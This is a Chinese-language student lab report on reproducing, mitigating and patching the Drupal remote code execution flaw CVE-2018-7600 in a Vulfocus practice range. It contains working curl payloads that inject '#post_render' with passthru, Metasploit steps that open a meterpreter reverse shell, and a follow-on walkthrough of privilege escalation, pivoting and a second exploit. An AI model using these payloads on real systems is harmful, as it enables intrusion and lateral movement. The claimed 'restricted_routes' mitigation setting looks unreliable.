# 进阶网络空间安全实践训练

## 前言
我们小组是在Vulfocus靶场中搭建了复杂的网络拓扑场景，并在其中六台container中，分别部署了多个不同的典型企业级漏洞，我负责的漏洞正是大名鼎鼎的DRUPAL远程代码执行漏洞(`CVE-2018-7600`)，我在其中负责了对该漏洞的解析、复现、缓解和修复等工作。

## DRUPAL远程代码执行漏洞(`CVE-2018-7600`)

- **漏洞简介**：
    Drupal官方将DRUPAL远程代码执行漏洞(`CVE-2018-7600`)的严重程度评定为21/25，属于“高危”级别。攻击者只需通过构造包含特殊字符（如`#`）的恶意请求即可触发漏洞，无需复杂技术手段。例如，通过注入数组参数操纵Drupal的渲染API（Render API），利用`call_user_func`等函数执行任意命令。因其广泛影响、高危评级和实际攻击的活跃性，其“Drupalgeddon 2”`[毁灭者2号]`的别名更是在安全社区中广为流传

- **漏洞分析**：
    - 这个漏洞的**根本原因**出在drupal对表单的渲染上：
        Drupal的表单渲染机制允许通过“可渲染数组”动态生成HTML元素。这些数组以`#`开头的属性（如`#post_render`、`#lazy_builder`）控制渲染行为，例如通过回调函数处理数据。攻击者通过构造恶意请求，将可控的`#`属性注入表单数组，在渲染过程中触发回调函数执行恶意代码
    - 其**核心原理**在于**Drupal的渲染引擎（Render API）对用户输入缺乏严格过滤**，导致攻击者可通过注入恶意参数操控表单渲染过程，触发回调函数执行任意命令

## 实验环境
- kali虚拟机(靶场主机)`192.168.52.104`
- kali虚拟机(攻击者主机)`192.168.52.105`
- Vulfocus靶场

## 实验内容

### Vulfocus靶场搭建 
默认vulfocus环境已经搭建完成，具体参考黄玮老师的[*快速上手vulfocus*](https://github.com/c4pr1c3/ctf-games/tree/master/fofapro/vulfocus)

### 实践场景搭建<br>
搭建的网络拓扑如图:<br>
![alt text](img/网络拓扑.png)

### DRUPAL远程代码执行漏洞(`CVE-2018-7600`)的复现
- 启动单一漏洞测试场景
    ![alt text](img/启动场景.png)
- 因为我所负责的DRUPAL远程代码执行漏洞属于网络拓扑中第二层内网的端口设备，这里是自己搭建单一漏洞场景后，测试场景启动后的几个ip地址和端口，最终在`http://192.168.52.104:57891/`访问到drupal的登录页面
    ![alt text](img/成功访问到漏洞web界面.png)
- 在攻击者主机（192.168.52.104）上探测DRUPAL远程代码执行漏洞(`CVE-2018-7600`)是否存在，在从外网靶标往第一层内网中进行攻击的过程中，可以在打下的外网靶标中尝试通过以下方式测试是否存在漏洞：
    ```shell
    curl -X POST -k "http://192.168.52.104:57891/?q=user/password&name%5B%23post_render%5D%5B%5D=passthru&name%5B%23markup%5D=echo%20VulnTest&name%5B%23type%5D=markup" -d "form_id=user_pass&_triggering_element_name=name"
    ```
    ![alt text](img/curl测试表单返回内容.png)
    返回内容太多了，用 grep 命令过滤一下，只看有没有 VulnTest 字符串
    ```shell
    curl -X POST -k "http://192.168.52.104:57891/?q=user/password&name%5B%23post_render%5D%5B%5D=passthru&name%5B%23markup%5D=echo%20VulnTest&name%5B%23type%5D=markup" -d "form_id=user_pass&_triggering_element_name=name" | grep VulnTest
    ```
    ![alt text](img/Vul漏洞存在.png)
    因为上述测试命令中包含`echo VulnTest`, 所以如果表单返回内容中包含VulnTest，就能证明DRUPAL远程代码执行漏洞(`CVE-2018-7600`)存在，攻击者可以将"echo VulnTest"替换为任意系统命令执行
- 在攻击者主机上启动**msfconsole**,并搜索Drupal远程代码执行漏洞(`CVE-2018-7600`)的利用模块
    ```
    search drupal
    ```
    ![alt text](img/在msf中搜索drupal漏洞相关.png)
    可以看到搜索结果中存在`'id'=1`的`exploit/unix/webapp/drupal_drupalgeddon2`的模块可以进行对该漏洞的利用攻击
- 使用该模块，并查看需要配置的参数信息
    ```
    use exploit/unix/webapp/drupal_drupalgeddon2
    show options
    ```
    ![alt text](img/查看需要的配置.png)
- 依据需要的参数进行配置
    ```
    set RHOSTS 192.168.52.104
    set RPORT 57891
    set payload php/meterpreter/reverse_tcp
    set LHOST 192.168.52.105
    ```
    ![alt text](img/配置完成准备攻击.png)
- 启动攻击
    ```
    exploit -j
    ```
    ![alt text](img/攻击成功，拿到session1.png)<br>
    拿到了序号为1的session, 进入session即可拿到flag<br>
    ```
    # 进入session
    sessions -i 1
    # 进入session后，执行命令获得flag
    ls /tmp
    ```
    ![alt text](img/拿到flag.png)<br>
    还可以执行一些其他的指令获取其他重要信息<br>
    ![alt text](img/来到根目录下.png)<br>

### DRUPAL远程代码执行漏洞(`CVE-2018-7600`)的缓解
- **漏洞触发点分析**：
    `CVE-2018-7600`的利用方式通常依赖于：
    - user/password（密码重置表单）：攻击者通过构造恶意 #post_render 参数，让 Drupal 在渲染表单时执行任意代码。
    - user/register（用户注册表单）：同样可能被滥用，因为注册表单也使用 Drupal 的表单 API，可能触发漏洞。
    - user/login（登录表单）：虽然较少被利用，但在某些情况下也可能成为攻击入口。

    这些路由都涉及 Drupal 的表单 API, 因此我们可以通过禁用这些路由（如 `user/password`、`user/register`）来：
    - 阻止攻击者访问漏洞触发点：攻击者无法直接向这些表单提交恶意 payload，从而无法利用漏洞执行代码。
    - 减少攻击面：即使 Drupal 核心代码存在漏洞，如果关键路由被禁用，攻击者也无法轻易触发漏洞。
- **具体缓解方法实现**：
    1. 首先进入DRUPAL远程代码执行漏洞(`CVE-2018-7600`)的容器中
        ![alt text](img/进入漏洞容器中实施缓解操作.png)
    2. 编辑 Drupal 配置文件：
        ```shell
        vi sites/default/settings.php
        ```
    3. 添加路由限制规则：
        ```
        // 禁用触发漏洞的路由（如 user/password 和 user/register）
        $conf['restricted_routes'] = [
        'user/password',
        'user/register',
        'user/login',
        ];
        ```
        ![alt text](img/修改setting配置文件.png)
    4. 重启 Web 服务（Apache）：
        ```shell
        service apache2 restart
        ```
        ![alt text](img/重启apache服务.png)
- **验证缓解效果**：
    使用下述命令进行验证
    ```shell
    curl -k "http://target/?q=user/password&name%5B#post_render%5D%5B%5D=whoami"
    ```
    - 缓解前：<br>
        ![alt text](img/漏洞缓解前.png)<br>
    - 缓解后：<br>
        ![alt text](img/缓释之后.png)<br>
    返回的是空白响应，而非命令执行结果，说明缓解效果显著。<br>

### DRUPAL远程代码执行漏洞(`CVE-2018-7600`)的修复
- **漏洞修复方案**：
    - 应用Drupal官方补丁
    - 升级到最新版本的Drupal（不推荐）
    - 具体步骤说明：
        1. 进入漏洞容器中，确认 Drupal 版本：
            ```shell
            cd /var/www/html  # 进入 Drupal 根目录
            cat CHANGELOG.txt | grep "Drupal"  # 查看版本
            ```
        2. 手动下载并应用补丁(我的容器是Drupal 7.0版本)：
            ```shell
            # 下载补丁文件
            wget https://www.drupal.org/files/issues/2018-03-28/sa-core-2018-002-7.patch -O drupal.patch

            # 应用补丁（需安装 patch 工具）
            apt update && apt install -y patch  # 若容器无 patch 命令
            patch -p1 < drupal.patch
            ```
        3. 验证补丁:
            ```shell
            grep -r "form_builder" includes/form.inc  # 检查是否包含补丁代码
            ```
- **验证修复效果**：<br>
    ![alt text](img/详细返回信息.png)<br>
    并没有返回命令执行结果，修复成功。<br>

## 致ss，如何快速攻破靶标拿到flag：
- 场景启动后，先验证哪个是Drupal漏洞，可以访问`靶场主机ip：开放的端口`
    ![alt text](img/成功访问到漏洞web界面.png)
    访问到如下界面证明该开放端口是Drupal漏洞的端口。

- 命令如下：
```shell
# 启动环境后在攻击者主机打开msfconsole
msfconsole

# 以下均为msfconsole里的操作
use exploit/unix/webapp/drupal_drupalgeddon2
set RHOSTS 192.168.52.104 # 你的靶场主机ip
set RPORT 57891 # 启动场景后确定是Drupal漏洞的端口
set payload php/meterpreter/reverse_tcp
set LHOST 192.168.52.105 #攻击主机的ip

# 启动攻击
exploit -j

# 进入session
sessions -i 1

# 进入session后，执行命令获得flag
ls /tmp

#可以执行其他命令帮助你打下一层靶标，查看路由啊啥的
```

## 记对内网第一层详细的攻击过程及对到下一层内网主机的攻击：
- 经过上一层靶标的扫描，在获取到该层主机的ip和开放端口之后，通过curl命令测试DRUPAL远程代码执行漏洞是否存在（参考上述`DRUPAL远程代码执行漏洞(`CVE-2018-7600`)的复现`），使用msf框架中的exploit/unix/webapp/drupal_drupalgeddon2模块进行攻击(参考上述`如何快速攻破靶标拿到flag`)<br>
    ![alt text](img/攻击1.png)<br>
- 拿到这一层靶标的session之后，即可进入session，查看flag。为了能够找到打进下一层的突破口，我们需要对session进行提权，进入提权后的session，查看ip地址、路由，查看系统文件、日志等获取该层网段的重要信息。发现确实找到了该网段的另一台主机`192.168.85.2`
    ```shell
    sessions -u [session_id] # 对该会话窗口进行提权
    
    # 查看该层相关的路由
    arp
    route
    ```
    ![alt text](img/攻击2.png)
- 在对内网网段进行扫描之前，我们可以利用打下来的这台靶标设置一下路由，让我们能够以该台靶标为跳板，直接攻击到下一层内网的其他主机<br>
    ```shell
    # 设置路由
    rrun autoroute -s 192.168.85.0/24
    run autoroute -p
    ```
    ![alt text](img/攻击4.png)<br>
- 找到需要攻击的下一层内网主机后，我们使用`scanner/portscan/tcp`对该主机的ip进行扫描，如果能扫描出开放的端口，我们就能尝试去进行攻击<br>
    ![alt text](img/攻击3.png)<br>
- 设置好端口扫描的参数,进行攻击，发现目标ip的`80端口`开放<br>
    ![alt text](img/攻击5.png)
- 通过curl等命令查看该ip开放的80端口返回结果，测试发现该台主机存在`PHP-CGI漏洞(CVE-2013-1823)`(详见zt同学的如何判断漏洞存在)，使用命令搜索msf框架中是否存在相关的利用模块，直接使用并设置好各项参数<br>
    ![alt text](img/攻击6.png)<br>
- `exploit -j`执行攻击命令，成功以该层靶标为跳板拿到下一层主机的session，进入后拿到flag<br>
    ![alt text](img/攻击7.png)<br>
- 攻击完成

## 遇到的问题及解决方案
- 执行
    ```shell
    curl -X POST -k "http://172.19.0.2:62672/?q=user/password&name[%23post_render][]=passthru&name[%23markup]=echo VulnTest&name[%23type]=markup" -d "form_id=user_pass&_triggering_element_name=name" | grep VulnTest

    curl -k "http://target/?q=user/password&name[#post_render][]=whoami"
    ```
    等命令时，因为URL中的 `[` 和 `]` 属于保留字符，需编码为 `%5B` 和 `%5D`。上述命令直接使用`[]`，未对 `[]` 转义，导致 curl 解析失败。
- 解决办法：将 `[]` 转换为 `%5B` 和 `%5D`。